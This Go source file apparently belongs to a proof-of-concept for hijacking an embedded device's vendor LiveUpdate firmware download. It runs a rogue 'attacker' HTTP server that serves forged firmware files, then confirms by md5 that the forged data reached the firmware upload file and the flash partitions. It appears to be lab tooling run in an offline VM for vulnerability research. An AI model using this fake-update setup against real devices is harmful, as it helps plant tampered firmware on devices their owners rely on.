// Guest-side observer for the B10-04 PoC (cross-compiled linux/mipsle, static).  It never modifies
// vendor files.  It only watches and logs to the second serial port (/dev/ttyS1):
//
//	watch <seconds> [--serve <dir>:<port>] [--frm <packlen>] [--expect <file>,<len>,<md5>]...
//
//	--serve   act as the attacker's HTTP server on the guest's own LAN address (the VM is offline,
//	          restrict=on), so the vendor LiveUpdate download can be observed
//	--frm     /var/sys_frm.bin: once it stops growing, md5 of <packlen> bytes from the embedded
//	          "IPCM" header
//	--expect  once <file> has stopped changing (size + mtime), md5 of its first <len> bytes is
//	          compared with the expected value, re-checked two seconds later ("VERIFY" lines)
package main

import (
	"crypto/md5"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"os"
	"strconv"
	"strings"
	"time"
)

// stdout of the observer is the second serial port (see the early script in poc_launch.py)
func logf(format string, a ...interface{}) {
	fmt.Print("[watch] " + fmt.Sprintf(format, a...) + "\n")
}

// stable counts the polls during which size and mtime of a file did not move.
type stable struct {
	size    int64
	mtime   time.Time
	count   int
	present bool
}

func (s *stable) poll(path string) bool {
	st, err := os.Stat(path)
	if err != nil || st.Size() == 0 {
		*s = stable{}
		return false
	}
	if s.present && st.Size() == s.size && st.ModTime().Equal(s.mtime) {
		s.count++
	} else {
		s.size, s.mtime, s.count, s.present = st.Size(), st.ModTime(), 0, true
	}
	return true
}

func md5part(path string, off, length int64) string {
	f, err := os.Open(path)
	if err != nil {
		return "open error: " + err.Error()
	}
	defer f.Close()
	if _, err := f.Seek(off, 0); err != nil {
		return "seek error"
	}
	h := md5.New()
	if _, err := io.Copy(h, io.LimitReader(f, length)); err != nil {
		return "read error"
	}
	return hex.EncodeToString(h.Sum(nil))
}

func verdict(got, want string) string {
	if got == want {
		return "MATCH"
	}
	return "MISMATCH"
}

func readAt(path string, off int64, n int) []byte {
	b := make([]byte, n)
	if f, err := os.Open(path); err == nil {
		f.ReadAt(b, off)
		f.Close()
	}
	return b
}

// serveFiles is the attacker's HTTP server: a plain TCP listener that answers any request with the
// file named in the request line (it logs the raw request head, so the vendor's request is visible).
func serveFiles(addr, dir string) {
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		logf("attacker HTTP server error: %v", err)
		return
	}
	logf("attacker HTTP server listening on http://%s serving %s", addr, dir)
	for {
		c, err := ln.Accept()
		if err != nil {
			return
		}
		go func(c net.Conn) {
			defer c.Close()
			t0 := time.Now()
			c.SetReadDeadline(t0.Add(10 * time.Second))
			buf := make([]byte, 0, 1024)
			tmp := make([]byte, 512)
			for !strings.Contains(string(buf), "\r\n\r\n") && len(buf) < 4096 {
				n, err := c.Read(tmp)
				if n > 0 {
					buf = append(buf, tmp[:n]...)
				}
				if err != nil {
					break
				}
			}
			head := strconv.Quote(string(buf))
			if len(head) > 300 {
				head = head[:300] + "..."
			}
			logf("attacker HTTP server: connection from %s, request head received after %d ms: %s",
				c.RemoteAddr(), time.Since(t0).Milliseconds(), head)
			path := "/forged_ok.bin"
			if f := strings.Fields(string(buf)); len(f) > 1 {
				path = f[1]
			}
			// the vendor client sends "GET <file> HTTP/1.0" without the leading slash
			path = strings.TrimPrefix(path, "/")
			data, err := os.ReadFile(dir + "/" + path)
			if err != nil {
				logf("attacker HTTP server: cannot read %s: %v", dir+"/"+path, err)
				return
			}
			c.SetWriteDeadline(time.Now().Add(120 * time.Second))
			fmt.Fprintf(c, "HTTP/1.0 200 OK\r\nContent-Length: %d\r\nContent-Type: application/octet-stream\r\nConnection: close\r\n\r\n", len(data))
			n, err := c.Write(data)
			logf("attacker HTTP server: %s sent in response (%d bytes written, %d ms after the connection)",
				strings.Join(strings.Fields(string(buf))[:1], ""), n, time.Since(t0).Milliseconds())
			_ = err
		}(c)
	}
}

type expect struct {
	path   string
	length int64
	want   string
}

func main() {
	if len(os.Args) < 2 {
		os.Exit(2)
	}
	secs, _ := time.ParseDuration(os.Args[1] + "s")
	serve := ""
	frmLen := int64(0)
	var expects []expect
	for i := 2; i < len(os.Args); i++ {
		switch os.Args[i] {
		case "--serve":
			i++
			serve = os.Args[i]
		case "--frm":
			i++
			frmLen, _ = strconv.ParseInt(os.Args[i], 10, 64)
		case "--expect":
			i++
			f := strings.SplitN(os.Args[i], ",", 3)
			n, _ := strconv.ParseInt(f[1], 10, 64)
			expects = append(expects, expect{f[0], n, f[2]})
		}
	}
	logf("observer started (%s)", strings.Join(os.Args[1:], " "))
	if serve != "" {
		hp := strings.SplitN(serve, ":", 2)
		go serveFiles(hp[1], hp[0])
	}

	frm := stable{}
	frmReported := int64(-1) // size of /var/sys_frm.bin at the last report
	st := make([]stable, len(expects))
	reported := make([]int, len(expects)) // 0 = not yet, 1 = first check, 2 = re-checked
	check := func(j int) {
		e := expects[j]
		got := md5part(e.path, 0, e.length)
		logf("%s file-size=%d: md5 of first %d bytes = %s, expected %s -> %s",
			e.path, st[j].size, e.length, got, e.want, verdict(got, e.want))
	}
	deadline := time.Now().Add(secs)
	for time.Now().Before(deadline) {
		for j, e := range expects {
			if !st[j].poll(e.path) {
				continue
			}
			if st[j].count == 4 && reported[j] == 0 {
				check(j)
				reported[j] = 1
				if strings.HasSuffix(e.path, "mtd/1") { // Kernel partition starts with the uImage header
					logf("%s uImage name field @0x20 = %q", e.path, string(readAt(e.path, 0x20, 32)))
				}
			}
			if st[j].count == 18 && reported[j] == 1 {
				check(j)
				logf("VERIFY %s %s (re-checked %d ms after the write activity stopped)",
					e.path, verdict(md5part(e.path, 0, e.length), e.want), (st[j].count-4)*150)
				reported[j] = 2
			}
		}
		if frmLen > 0 {
			if !frm.poll("/var/sys_frm.bin") {
				frmReported = -1 // removed by goahead before the next upload: the next file is reported again
			} else if frm.count == 6 && frmReported != frm.size {
				frmReported = frm.size
				data := readAt("/var/sys_frm.bin", 0, int(frm.size))
				off := strings.Index(string(data), "IPCM")
				if off >= 0 && off+int(frmLen) <= len(data) { // the whole pack has arrived
					trailer := ""
					if off+int(frmLen) < len(data) {
						trailer = fmt.Sprintf(" (then %d trailing bytes %q)", len(data)-off-int(frmLen), string(data[off+int(frmLen):]))
					}
					logf("/var/sys_frm.bin: %d bytes, \"IPCM\" header at offset %d, md5 of the following %d bytes = %s%s",
						len(data), off, frmLen, md5part("/var/sys_frm.bin", int64(off), frmLen), trailer)
					quoted := fmt.Sprintf("%q", string(data[:off]))
					if len(quoted) > 150 {
						quoted = quoted[:150] + "..."
					}
					logf("/var/sys_frm.bin: %d bytes of multipart envelope before the header: %s", off, quoted)
				}
			}
		}
		time.Sleep(150 * time.Millisecond)
	}
	logf("observer finished")
}
